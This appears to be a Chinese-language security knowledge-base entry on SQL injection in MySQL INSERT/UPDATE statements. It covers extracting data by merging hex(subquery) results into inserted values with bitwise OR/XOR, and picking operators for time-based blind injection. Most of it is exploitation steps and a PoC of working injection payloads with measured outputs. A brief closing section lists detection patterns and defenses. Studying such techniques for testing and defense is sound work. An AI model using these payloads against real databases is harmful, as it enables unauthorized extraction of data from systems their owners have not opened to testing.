---
id: web-generic-sqli-mysql-insert-update-bitwise-operator-echo-timeblind
title: MySQL INSERT/UPDATE 型注入点的运算符取数：数值/字符列用按位或 | 或按位异或 ^ 把 hex(子查询) 并入插入值回显（超 bigint 上限用 substr 分段），时间盲注按 int/字符型选 and/or/xor/四则/位运算
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-insert-update-bitwise-arithmetic-operator-echo-time-blind
tags:
- sqli
- mysql
- insert
- update
- bitwise
- time-blind
- hex
- echo
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1447
  verified_at: '2026-12-21T01:29:15+08:00'
  notes: 已对照原文全文（本文无图片）核对：按位或/按位异或回显语句与 select unhex 结果、bigint 上限 9223372036854775807 与 substr 分段、int 型 and/&&/or/||/xor 及四则/位运算 sleep 实测、字符型逻辑运算当 0 不能用 &&/and 均与原文一致；ctf 为原文示例表名
url: /docs/web/generic/sqli/web-generic-sqli-mysql-insert-update-bitwise-operator-echo-timeblind/
draft: false
kb_aliases:
- INSERT 注入 按位或 回显
- UPDATE 注入 按位异或 回显
- Insert 型注入 位运算取数
- xor sleep 时间盲注
- INSERT 注入 运算符 时间盲注
- hex(database()) 回显
---

## 一句话结论

MySQL 的 INSERT/UPDATE 型注入点没有结果集可回显时，可以用「可逆运算符」把子查询结果并进被写入的值：拼接基值为 0 时用按位或 `0 | (select hex(database()))`，基值非 0（如 100）时用按位异或 `100 ^ (select hex(database()))`（库里得到异或后的 hex，再 `select unhex(100 ^ 74657338)` 还原）；hex 超过 MySQL bigint 上限 9223372036854775807 会被钳到该值，要用 substr 分段。时间盲注要按列类型选运算符：int 型 `and/&&` 前值不能为 0、`or/||` 前值不能为 1、`xor` 无要求（推荐），四则 `+ - * /` 与位运算 `& |` 都可用；字符型参与逻辑运算被当成 0，不能用 `&&/and`，可用 `or/||/xor/+ - * / | &`。

## 原理

- **为什么需要运算符**：INSERT 的 VALUES 列、UPDATE 的 SET 赋值位置都嵌在写语句里，没有 SELECT 结果集可直接回显。把标量子查询 `(select hex(database()))` 与语句里原有的值做运算，只要运算可逆，就能从写入结果反推查询值——「有回显」指写入的字段值之后能被读到（如列表页或被再查询）。
- **按位或 `|`（基值为 0）**：`insert into ctf values (0 | (select hex(database())),'0','test','0')` 后 `userid=74657374`，`select unhex(74657374)` → `test`。字符型同样：`'0' | (select hex(database()))` 也得 74657374。
- **按位异或 `^`（基值非 0，如 100）**：`insert into ctf values (100 ^ (select hex(database())), ...)` 后 `userid=74657338`，再 `select unhex(100 ^ 74657338)` → `test`（异或两次还原）。字符型 `'100' ^ (select hex(database()))` 同理。
- **其他可逆运算符**：`+ - * /` 同样可用于回显；而逻辑运算 `or, ||, xor (逻辑), &&, and` 的结果只有 0 或 1，不能用于数据回显，只能做盲注。
- **bigint 上限**：查询到的数据经 hex 转换后，若值大于 MySQL bigint 最大值 9223372036854775807，取到的数据均为 9223372036854775807，此时要用 `substr` 等分段获取数据。
- **时间盲注的运算符约束（int 型）**：`0 && sleep(2)` 不睡、`1 && sleep(2)` 睡 2s（and 前 int 不能为 0）；`0 || sleep(2)` 睡、`1 || sleep(2)` 不睡（or 前 int 不能为 1）；`0 xor sleep(2)` 与 `1 xor sleep(2)` 都睡（xor 对前值无要求，推荐）。四则 `0+sleep(2)`、`0-sleep(2)`、`0*sleep(2)`、`0/sleep(2)` 与位运算 `0&sleep(2)`、`0|sleep(2)` 都能睡。
- **时间盲注的运算符约束（字符型）**：字符型做逻辑运算时被当作 0，`'test' and sleep(2)` / `'test' && sleep(2)` 不睡；`'test' || sleep(2)`、`'test' or sleep(2)`、`'test' xor sleep(2)`、`'test' | sleep(2)`、`'test' & sleep(2)`、`'test'+ sleep(2)`、`-`、`*`、`/` 都能睡。

## 触发条件

- MySQL 注入点落在 INSERT 的 VALUES 数值/字符列，或 UPDATE 的 SET 赋值表达式里（没有 SELECT 结果集回显）。
- 回显路线：写入后的字段值能在某处被读到（页面列表/详情，或能再查该表）。
- 盲注路线：可用 `sleep()` 且能观察响应时间。
- 已知（或可推断）该列是 int 还是字符类型，以决定运算符。

## 利用步骤

1. 判断注入列类型（int 还是字符型）与位置上的原有基值（0、100 或字符串）。
2. 回显路线：基值 0 → `0 | (select hex(database()))`；基值 100 → `100 ^ (select hex(database()))`；字符列同理加引号。
3. 读回写入值（select 该表或页面回显），异或路线再 `select unhex(100 ^ <读回值>)`（在 SQL 里也可 `unhex(100^74657338)`）还原明文。
4. hex 超过 9223372036854775807 → 用 substr 分段取值。
5. 不回显时走时间盲注：int 型首选 `xor sleep(n)`，或 `1 && sleep(n)` / `0 || sleep(n)`；字符型用 `'test' || sleep(n)` / `xor` / 四则 / 位运算（不能用 `&&`、`and`）。

## PoC

```sql
-- int 型按位或回显
insert into ctf values (0 | (select hex(database())),'0','test','0');
select * from ctf;          -- userid = 74657374
select unhex(74657374);     -- test

-- int 型按位异或回显（基值 100）
insert into ctf values (100 ^ (select hex(database())),'0','test','0');
select * from ctf;              -- userid = 74657338
select unhex(100^74657338);     -- test

-- 字符型按位或 / 异或
insert into ctf values (100 ,'0'| (select hex(database())) ,'test','0');   -- username = 74657374
insert into ctf values (100 ,'100' ^ (select hex(database())) ,'test','0'); -- username = 74657338

-- int 型时间盲注：and 前 int 不能为 0；or 前 int 不能为 1；xor 无要求
insert into ctf values (0 && sleep(2),'test','test','0');  -- 0.03s 不睡
insert into ctf values (1 && sleep(2),'test','test','0');  -- 2.02s
insert into ctf values (0 || sleep(2),'test','test','0');  -- 2.03s
insert into ctf values (1 || sleep(2),'test','test','0');  -- 0.02s 不睡
insert into ctf values (0 xor sleep(2),'test','test','0'); -- 2.09s
insert into ctf values (1 xor sleep(2),'test','test','0'); -- 2.01s
-- int 型四则与位运算也都能睡（0+sleep(2)/0-sleep(2)/0*sleep(2)/0/sleep(2)/0&sleep(2)/0|sleep(2)）

-- 字符型时间盲注：逻辑运算当 0，不能用 and/&&
insert into ctf values (0,'test' and sleep(2),'test','0'); -- 0.03s 不睡
insert into ctf values (0,'test' || sleep(2),'test','0');  -- 2.03s
insert into ctf values (0,'test'xor sleep(2),'test','0');  -- 2.02s
insert into ctf values (0,'test'| sleep(2),'test','0');    -- 2.03s
insert into ctf values (0,'test'& sleep(2),'test','0');    -- 2.03s
-- 'test'+ / - / * / sleep(2) 同样 2.02s 起
```

## 变体与关联

- [[web-generic-sqli-insert-visible-field-function-readback]]：INSERT 注入无结果集时把函数结果直接写成可见字段再回读（不依赖运算符）。
- [[web-generic-sqli-zzcms-adv2-update-bitwise-or-time-blind]]：UPDATE 目标行不存在时用位或强制求值的时间盲注（同运算符、具体产品场景）。
- [[web-generic-sqli-orderby-bitwise-or-expression-blind]]：ORDER BY 表达式的位运算布尔盲注。
- [[web-generic-sqli-xor-boolean-oracle-no-equal-sign]]：XOR 当比较运算符造时间盲注 oracle。
- [[web-generic-sqli-mysql-clause-position-injection-matrix]]：按语句子句定位注入点与各 clause 的 PoC 形态。

## 检测与防御

- 检测：WAF/日志中 INSERT/UPDATE 语句出现 `| (select`、`^ (select`、`xor sleep`、`hex(database())` 等模式。
- 防御：参数化查询/预编译；数据库账号最小权限；错误与查询结果不回显给前端。
